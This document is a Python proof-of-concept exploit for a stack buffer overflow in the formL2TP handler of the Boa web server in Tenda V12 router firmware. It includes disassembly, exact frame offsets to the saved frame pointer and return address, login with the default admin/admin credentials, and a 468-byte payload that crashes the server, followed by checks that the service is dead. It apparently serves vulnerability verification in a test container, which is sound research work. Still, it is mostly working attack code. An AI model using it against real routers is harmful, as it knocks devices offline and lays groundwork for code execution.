#!/usr/bin/env python3
"""VULN-v12-bof-forml2tp -- Tenda V12 V56.1.1.11 /boaform/formL2TP stack buffer overflow.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formL2TP @ 0x43bce4 (registered by boaFormDefine as /boaform/formL2TP)

Root cause (static, from work/rootfs/bin/boa):
  formL2TP reads the request parameter "server" with boaGetVar and copies it
  with strcpy() into a local buffer, with no length check:

      0x43bf08  lw   $t8, -0x6efc($gp)   ; GOT[strcpy]  (0x4cf420)
      0x43bf0c  move $t9, $t8
      0x43bf10  jalr $t9                 ; strcpy(fp+0x3a4, boaGetVar(req,"server",""))

  The destination is $fp+0x3a4.  formL2TP allocates a 0x580-byte frame:
      0x43bcf0  addiu $sp, $sp, -0x580
      0x43bcf4  sw    $ra, 0x57c($sp)
      0x43bcf8  sw    $fp, 0x578($sp)
  so the saved $fp is 0x578-0x3a4 = 0x1d4 (468) bytes after the copy destination
  and the saved $ra is 0x57c-0x3a4 = 0x1d8 (472) bytes after it.

  Reachability: the same handler only enters the "add L2TP entry" branch when
  the parameter addL2TP is non-empty (0x43bebc: lb $t8,($t8); beqz -> 0x43c678),
  the "list" (lst) and "enable" (l2tpen=1) actions are skipped otherwise.

Observed behaviour on this image (each run against a fresh container):
  server=7   bytes -> HTTP 200, Boa stays alive
  server=467 bytes -> HTTP 200, Boa stays alive   (NUL ends at fp+0x577)
  server=468 bytes -> the connection is closed without a response and the
                      Boa process is gone (the NUL lands on the saved $fp at
                      fp+0x578, so the function restores a corrupted frame
                      pointer); further requests to :80 fail.

The handler must be reached with an admin session: Boa's "Auth /boaform/admin"
gate redirects unauthenticated requests to /admin/login.asp.  Default
credentials admin/admin (as seeded from /etc/config_default.xml); Boa remembers
the authorisation by client IP (no cookie).

Usage:
    python3 poc/vuln-v12-bof-forml2tp.py --target http://127.0.0.1:56809
    python3 poc/vuln-v12-bof-forml2tp.py --target 127.0.0.1 --port 56809

Every request carries the X-Repro-Nonce header (from $REPRO_NONCE) so the
captured pcap is bound to this verification run.
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {
        "Host": "%s:%s" % (host, port),
        "Connection": "close",
    }
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# Offsets from the strcpy destination (fp+0x3a4) to the saved frame slots.
OFF_SAVED_FP = 0x1d4   # 468 bytes  (0x578 - 0x3a4)
OFF_SAVED_RA = 0x1d8   # 472 bytes  (0x57c - 0x3a4)
TRIGGER_LEN = OFF_SAVED_FP        # 468 -> NUL lands on the saved $fp
SAFE_LEN = OFF_SAVED_FP - 1       # 467 -> NUL ends one byte short of $fp
PATH = "/boaform/formL2TP"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    # --- 0. baseline: the service answers the login page -------------------
    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # --- 1. admin session (Boa tracks authorisation by client IP) ----------
    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # --- 2. control: a short "server" is accepted and Boa survives ---------
    r, err = post_form(host, port, PATH, {"addL2TP": "1", "server": "1.2.3.4"})
    st = r.status if r is not None else 0
    ok_control = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：addL2TP=1 & server=1.2.3.4（7 字节）→ 200 且 Boa 存活",
               ok_control, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- 3. control at the boundary: 467 bytes (NUL ends at fp+0x577) ------
    r, err = post_form(host, port, PATH, {"addL2TP": "1", "server": "A" * SAFE_LEN})
    st = r.status if r is not None else 0
    ok_safe = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：server=%d 字节（差 1 字节到 saved $fp）→ 200 且 Boa 存活" % SAFE_LEN,
               ok_safe, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- 4. trigger: 468 bytes -> NUL lands on saved $fp (fp+0x578) --------
    r, err = post_form(host, port, PATH, {"addL2TP": "1", "server": "A" * TRIGGER_LEN})
    st = r.status if r is not None else 0
    # The handler dies inside the corrupted return path, so the socket is closed
    # with no response bytes at all (r is None, or a Resp with an empty raw body).
    closed = (r is None) or (st is None) or (st == 0)
    checks.add("触发：server=%d 字节（NUL 落在 saved $fp@fp+0x578）→ 连接无响应断开" % TRIGGER_LEN,
               closed, "status=%s raw=%d err=%s" % (st, len(r.raw) if r else 0, err or ""))

    # --- 5. the Boa process is gone: subsequent requests fail --------------
    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("触发后 Boa 进程死亡（随后的 /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formL2TP strcpy@0x43bf10(fp+0x3a4, boaGetVar 'server') frame=0x580 saved $fp@0x578/$ra@0x57c; "
        "control server=7B/467B -> HTTP 200 alive; trigger server=468B -> connection closed, "
        "later GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formL2TP overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
